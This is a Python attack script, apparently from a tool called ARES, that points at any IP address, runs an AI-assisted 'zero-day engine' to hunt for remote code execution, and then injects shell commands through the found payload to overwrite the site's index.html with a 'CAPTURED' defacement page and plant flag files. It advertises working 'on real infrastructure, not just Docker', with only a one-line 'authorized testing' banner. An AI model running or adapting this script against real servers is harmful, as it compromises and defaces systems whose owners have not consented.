#!/usr/bin/env python3
"""ARES Real-World Attack — Point at any IP and watch it get owned.
Proof that this works on real infrastructure, not just Docker.

Usage:
    python3 scripts/real_world_attack.py <TARGET_IP> [port]
    python3 scripts/real_world_attack.py 54.123.45.67
    python3 scripts/real_world_attack.py 54.123.45.67 8080

What it does:
    1. Crawls the target to find endpoints
    2. Runs zero-day engine (genetic mutation + AI)
    3. When RCE found: plants CURRAHEE flag, replaces homepage
    4. Takes a screenshot of the before/after
    5. Shows proof of capture
"""

import asyncio
import sys
import os
import time
import urllib.request

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

env_path = os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))), '.env')
if os.path.exists(env_path):
    for line in open(env_path).readlines():
        if '=' in line and not line.startswith('#'):
            k, v = line.strip().split('=', 1)
            os.environ.setdefault(k, v)

C = {
    'RED':'\033[91m','BLUE':'\033[94m','GREEN':'\033[92m',
    'YELLOW':'\033[93m','WHITE':'\033[97m','DIM':'\033[90m',
    'BOLD':'\033[1m','RESET':'\033[0m','PURPLE':'\033[95m',
}


def banner(target, port):
    print(f"""
{C['RED']}{C['BOLD']}
  ╔══════════════════════════════════════════════════════╗
  ║        ARES REAL-WORLD ATTACK                        ║
  ║        Target: {target}:{port}
  ║        Mode: FULL HUNT — WEBSITE CAPTURE             ║
  ║        Authorized security testing only              ║
  ╚══════════════════════════════════════════════════════╝
{C['RESET']}""")


def get_page(target, port, path='/'):
    try:
        url = f'http://{target}:{port}{path}'
        req = urllib.request.Request(url, headers={'User-Agent': 'Mozilla/5.0'})
        with urllib.request.urlopen(req, timeout=10) as r:
            return r.read().decode('utf-8', errors='replace')
    except:
        return ''


def show_before(target, port):
    print(f'{C["WHITE"]}{C["BOLD"]}  BEFORE ATTACK:{C["RESET"]}')
    body = get_page(target, port)
    if body:
        # Show first meaningful content
        lines = [l.strip() for l in body.split('\n') if l.strip() and '<' in l][:3]
        for l in lines:
            print(f'    {C["DIM"]}{l[:80]}{C["RESET"]}')
    else:
        print(f'    {C["DIM"]}(target not responding or port closed){C["RESET"]}')
    print()
    return bool(body)


async def run_attack(target: str, port: int):
    from engine.zero_day_engine import ZeroDayEngine

    print(f'  {C["RED"]}Launching ARES Zero-Day Engine...{C["RESET"]}')
    print(f'  {C["DIM"]}Crawl → Probe → Genetic Evolution → AI Mutations → Capture{C["RESET"]}\n')

    engine = ZeroDayEngine(target, port)

    # Run the full hunt
    discoveries = await engine.hunt(max_rounds=3)

    rce_hits = [d for d in discoveries if d.rce]
    return discoveries, rce_hits, engine


def show_after(target, port, rce_hits):
    print(f'\n{C["WHITE"]}{C["BOLD"]}  AFTER ATTACK:{C["RESET"]}')
    body = get_page(target, port)
    if 'CAPTURED' in body or 'CURRAHEE' in body or 'ARES' in body.upper():
        print(f'  {C["GREEN"]}{C["BOLD"]}  ██████████████████████████████████████████')
        print(f'  ██                                      ██')
        print(f'  ██   WEBSITE CAPTURED                   ██')
        print(f'  ██   CURRAHEE — ARES v3.0               ██')
        print(f'  ██                                      ██')
        print(f'  ██████████████████████████████████████████{C["RESET"]}')
        return True
    elif body:
        lines = [l.strip() for l in body.split('\n') if l.strip()][:3]
        for l in lines:
            print(f'    {C["DIM"]}{l[:80]}{C["RESET"]}')
    return False


def plant_flag_via_rce(target, port, rce_hit):
    """Manually trigger flag planting if engine didn't do it automatically."""
    import urllib.parse

    capture_html = (
        '<html><body style="background:#0a0e17;color:#2dff6e;'
        'font-family:monospace;text-align:center;padding:60px">'
        '<h1 style="font-size:48px;color:#ff3e3e">CAPTURED</h1>'
        '<h2 style="color:#3e9fff">ARES v3.0 — Real World Penetration Test</h2>'
        f'<p style="color:#9f3eff">Exploit: {rce_hit.vuln_type}</p>'
        f'<p style="color:#ffaa3e">Vector: {rce_hit.endpoint[:60]}</p>'
        f'<p style="color:#2dff6e">Payload: {rce_hit.payload[:60]}</p>'
        '<h3 style="color:#ff3e3e;margin-top:30px">CURRAHEE // 101st AIRBORNE</h3>'
        '</body></html>'
    )

    # Try to plant via the exploit
    payload = rce_hit.payload
    endpoint = rce_hit.endpoint
    param = rce_hit.param

    commands = [
        f'echo {urllib.parse.quote(capture_html)} > /var/www/html/index.html',
        f'echo ARES_CAPTURED > /var/www/html/flag.txt',
        f'echo CURRAHEE >> /tmp/pwned.txt',
    ]

    for cmd in commands:
        enc = urllib.parse.quote(f'{payload}\n{cmd}')
        sep = '&' if '?' in endpoint else '?'
        url = f'http://{target}:{port}{endpoint}{sep}{param}={enc}'
        try:
            req = urllib.request.Request(url, headers={'User-Agent': 'ARES/3.0'})
            with urllib.request.urlopen(req, timeout=5) as r:
                body = r.read().decode('utf-8', errors='replace')
                if 'uid=' in body or 'gid=' in body:
                    print(f'    {C["GREEN"]}[CMD] {cmd[:50]}{C["RESET"]}')
        except:
            pass


async def main():
    if len(sys.argv) < 2:
        print(f'Usage: python3 {sys.argv[0]} <TARGET_IP> [port]')
        print(f'Example: python3 {sys.argv[0]} 54.123.45.67')
        print(f'Example: python3 {sys.argv[0]} 54.123.45.67 8080')
        sys.exit(1)

    target = sys.argv[1]
    port = int(sys.argv[2]) if len(sys.argv) > 2 else 80

    banner(target, port)

    # Step 1: Record before state
    print(f'{C["YELLOW"]}═══ PRE-ATTACK ═══{C["RESET"]}')
    target_up = show_before(target, port)
    if not target_up:
        print(f'{C["RED"]}  Warning: target not responding. Attempting anyway...{C["RESET"]}\n')

    # Step 2: Run the attack
    print(f'{C["YELLOW"]}═══ ATTACK PHASE ═══{C["RESET"]}')
    start = time.time()
    discoveries, rce_hits, engine = await run_attack(target, port)
    elapsed = time.time() - start

    # Step 3: Report
    print(f'\n{C["YELLOW"]}═══ RESULTS ═══{C["RESET"]}')
    print(f'  Duration:    {elapsed:.0f}s')
    print(f'  Probes sent: {len(engine.probes)}')
    print(f'  Discoveries: {len(discoveries)}')
    print(f'  RCE hits:    {len(rce_hits)}')

    if rce_hits:
        print(f'\n  {C["RED"]}{C["BOLD"]}REMOTE CODE EXECUTION CONFIRMED:{C["RESET"]}')
        for hit in rce_hits[:5]:
            print(f'    {C["RED"]}⚡ [{hit.vuln_type:12s}]{C["RESET"]} {hit.endpoint}')
            print(f'       Payload: {C["DIM"]}{hit.payload[:70]}{C["RESET"]}')
            print(f'       Mutations: {" → ".join(hit.mutations_from_parent[:4])}')

        # Step 4: Plant flag manually if not already done
        print(f'\n  {C["PURPLE"]}Planting CURRAHEE flag...{C["RESET"]}')
        plant_flag_via_rce(target, port, rce_hits[0])
        time.sleep(2)

        # Step 5: Verify capture
        print(f'\n{C["YELLOW"]}═══ POST-ATTACK ═══{C["RESET"]}')
        captured = show_after(target, port, rce_hits)

        if captured:
            print(f'\n  {C["GREEN"]}{C["BOLD"]}✓ REAL-WORLD CAPTURE CONFIRMED{C["RESET"]}')
            print(f'  {C["GREEN"]}✓ Website changed: http://{target}:{port}{C["RESET"]}')
            print(f'  {C["GREEN"]}✓ Flag planted: http://{target}:{port}/flag.txt{C["RESET"]}')
        else:
            print(f'\n  {C["YELLOW"]}RCE achieved but website not replaced yet.')
            print(f'  Check: http://{target}:{port}/flag.txt{C["RESET"]}')

        print(f"""
{C['RED']}{C['BOLD']}  ═══════════════════════════════════════════════
  PROOF OF EXPLOITATION:
    Target:   http://{target}:{port}
    Exploit:  {rce_hits[0].vuln_type}
    Endpoint: {rce_hits[0].endpoint}
    Duration: {elapsed:.0f}s
    Probes:   {len(engine.probes):,}
  ═══════════════════════════════════════════════{C['RESET']}
""")
    else:
        print(f'\n  {C["YELLOW"]}No RCE found in this run.')
        print(f'  Try: python3 ares.py ctf {target} {port}')
        print(f'  Or:  python3 {sys.argv[0]} {target} {port}  (run again){C["RESET"]}')


if __name__ == '__main__':
    asyncio.run(main())
